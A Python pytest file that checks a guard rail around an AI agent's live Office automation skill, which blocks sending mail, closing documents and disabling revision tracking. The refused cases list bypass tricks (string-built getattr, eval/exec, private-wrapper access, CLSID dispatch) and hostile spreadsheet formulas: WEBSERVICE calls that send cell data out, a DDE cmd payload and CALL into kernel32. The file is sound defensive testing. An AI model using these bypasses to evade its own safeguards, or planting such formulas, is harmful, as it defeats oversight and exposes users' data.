# SPDX-FileCopyrightText: 2026 Integritás Hatóság (Integrity Authority, Hungary) and contributors
# SPDX-License-Identifier: MIT
"""office.refuse(): the guard rail office_exec and the daemon put in front of
every snippet. It is not a security boundary, but the obvious spellings of a
bypass a review found must be refused, and ordinary text must not be."""
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / ".agents" / "skills" / "office-live" / "scripts"))
import office  # noqa: E402
import outlook  # noqa: E402


def refused(code):
    answer = office.refuse(code)
    return answer is not None and answer["ok"] is False and answer["error"].startswith("refused")


@pytest.mark.parametrize("code", [
    # the plain forms
    "m.Send()",
    "doc.AcceptAllRevisions()",
    "doc.Revisions(1).Accept()",
    "doc.Revisions.RejectAll()",
    "doc.SaveAs2(r'C:\\x.docx')",
    "doc.Close()",
    "app.Quit()",
    "doc.TrackRevisions = False",
    "app.DisplayAlerts = 0",
    # the bypasses the review listed
    "getattr(m, 'Se' + 'nd')()",
    "getattr(m, ''.join(['Se', 'nd']))()",
    "getattr(m, 'SEND'.lower())()",
    "m.Send ()",
    "m.Send\t()",
    "f = m.Send\nf()",
    "m.send()",
    "m.SEND()",
    "import win32com.client\nwin32com.client.Dispatch('outlook.application')",
    "import win32com.client as w\nw.GetActiveObject('OUTLOOK.Application')",
    "w.Dispatch('Outlook.' + 'Application')",
    "w.Dispatch('{0006F03A-0000-0000-C000-000000000046}')",
    "get_app('outlook')",
    "get_app('OutLook')",
    "import outlook\noutlook._unwrap(m).Send()",
    "import outlook\nraw = outlook._unwrap(m)",
    "from outlook import _unwrap",
    "from outlook import _raw_app as a",
    "m._o",
    "doc._oleobj_.Invoke(1, 0, 1, 1)",
    "object.__getattribute__(m, '_o')",
    "name = input()\ngetattr(m, name)()",
    "getattr(m, x)",
    "setattr(doc, 'TrackRevisions', False)",
    "setattr(doc, 'Track' + 'Revisions', flag)",
    "setattr(app, 'DisplayAlerts', False)",
    "eval('m.Se' + 'nd()')",
    "exec(code)",
    "import operator\noperator.methodcaller('Send')(m)",
    "doc.TrackRevisions = flag",
    "doc.TrackRevisions, x = False, 1",
    # formulas that reach the network or another program
    "ws.Range('A1').Formula = '=WEBSERVICE(\"https://example.org/?q=\" & A2)'",
    "ws.Range('A1').Formula = '=FILTERXML(WEBSERVICE(\"https://example.org\"), \"//a\")'",
    "ws.Range('A1').Value = '=webservice(\"http://x\")'",
    "ws.Range('A1').Formula = '=WEB' + 'SERVICE(\"http://x\")'",
    "ws.Range('A1').Formula = f'=WEBSERVICE(\"{url}\")'",
    "ws.Range('A1').Formula = '=IMAGE(\"https://example.org/a.png\")'",
    "ws.Range('A1').Formula = '=RTD(\"prog.id\",,\"x\")'",
    "ws.Range('A1').Value = \"=cmd|' /c calc'!A0\"",
    "ws.Range('A1:B1').Value = [['ok', '=CALL(\"kernel32\",\"x\",\"J\")']]",
])
def test_refused(code):
    assert refused(code), code


@pytest.mark.parametrize("code", [
    "app, doc = attach('word')\ndoc.TrackRevisions = True",
    "doc.TrackRevisions = 1",
    "m = new_mail(to='a@example.org', subject='x', body='Please SaveAs and Send it, then Close.')",
    "m.Display()",
    "ws.Range('A1').Formula = '=HYPERLINK(\"https://example.org\", \"site\")'",
    "ws.Range('A1').Formula = '=SUM(A2:A9)'",
    "ws.Range('A1').Value = '- call (555) 0100'",
    "for name in ('Subject', 'To'):\n    print(getattr(m, name))",
    "print({n: getattr(m, n) for n in ['Subject', 'CC']})",
    "hasattr(doc, x)",
    "type(doc).__name__",
    "import office as _o\nresult = _o.status()",
    "x = 1 +",                       # does not parse: checked again after snippet_fix
    "doc.Content.Find.Execute(FindText='a', ReplaceWith='b', Replace=2)",
])
def test_allowed(code):
    assert office.refuse(code) is None, code


def test_refusal_says_it_is_a_guard_rail_not_a_boundary():
    answer = office.refuse("m.Send()")
    assert "not a security boundary" in answer["hint"]


def test_network_formula():
    assert office.network_formula("=WEBSERVICE(\"http://x\")")
    assert office.network_formula("  =image(\"https://x/a.png\")")
    assert office.network_formula("+cmd|' /c calc'!A0")
    assert not office.network_formula("=HYPERLINK(\"http://x\")")
    assert not office.network_formula("WEBSERVICE( is an Excel function")
    assert not office.network_formula(42)


def test_the_kernel_checks_again_after_snippet_fix(monkeypatch):
    import office_kernel
    import snippet_fix
    monkeypatch.setattr(snippet_fix, "autofix", lambda code, ns: ("m.Send()", ["made up"]))
    answer = office_kernel._execute("x = 1")
    assert answer["ok"] is False and "sending" in answer["error"]


def test_the_daemon_checks_again_after_snippet_fix(monkeypatch):
    import snippet_fix
    monkeypatch.setattr(snippet_fix, "autofix", lambda code, ns: ("doc.Close()", []))
    answer = office._handle({"op": "exec", "code": "x = 1"}, {})
    assert answer["ok"] is False and "close_doc" in answer["error"]


class _Item:
    """A stand-in for an Outlook COM object under dynamic dispatch, where
    member names are matched without regard to case."""
    _oleobj_ = object()
    Class = 43

    def __getattr__(self, name):
        if name.lower() == "send":
            raise AssertionError("Send reached the COM object")
        raise AttributeError(name)


@pytest.mark.parametrize("name", ["Send", "send", "SEND", "sEnD"])
def test_the_outlook_wrapper_refuses_send_in_any_case(name, monkeypatch):
    monkeypatch.setattr(outlook.ai_mark, "_typelib", lambda obj: "Outlook")
    guarded = outlook._Guarded(_Item())
    with pytest.raises(office.OfficeError, match="refused"):
        getattr(guarded, name)()


@pytest.mark.parametrize("name", ["UnRead", "unread", "CATEGORIES"])
def test_the_outlook_wrapper_refuses_mailbox_sets_in_any_case(name, monkeypatch):
    monkeypatch.setattr(outlook.ai_mark, "_typelib", lambda obj: "Outlook")
    guarded = outlook._Guarded(_Item())
    with pytest.raises(office.OfficeError, match="refused"):
        setattr(guarded, name, False)


def test_insert_content_refuses_a_network_formula_in_an_excel_table(monkeypatch):
    # Table rows often come from a mail or a document: a cell text that is a
    # network formula must not land in Excel, where it would run.
    import edit

    class Sheet:
        UsedRange = None
        Name = "Sheet1"

    monkeypatch.setattr(edit, "_sheet", lambda t: Sheet())
    target = edit.Target("excel", object())
    rows = [["name", "value"], ["x", '=FILTERXML(WEBSERVICE("https://example.org"),"//a")']]
    with pytest.raises(office.OfficeError, match="refused"):
        edit._insert_excel(target, [("table", rows)], None, None, None)
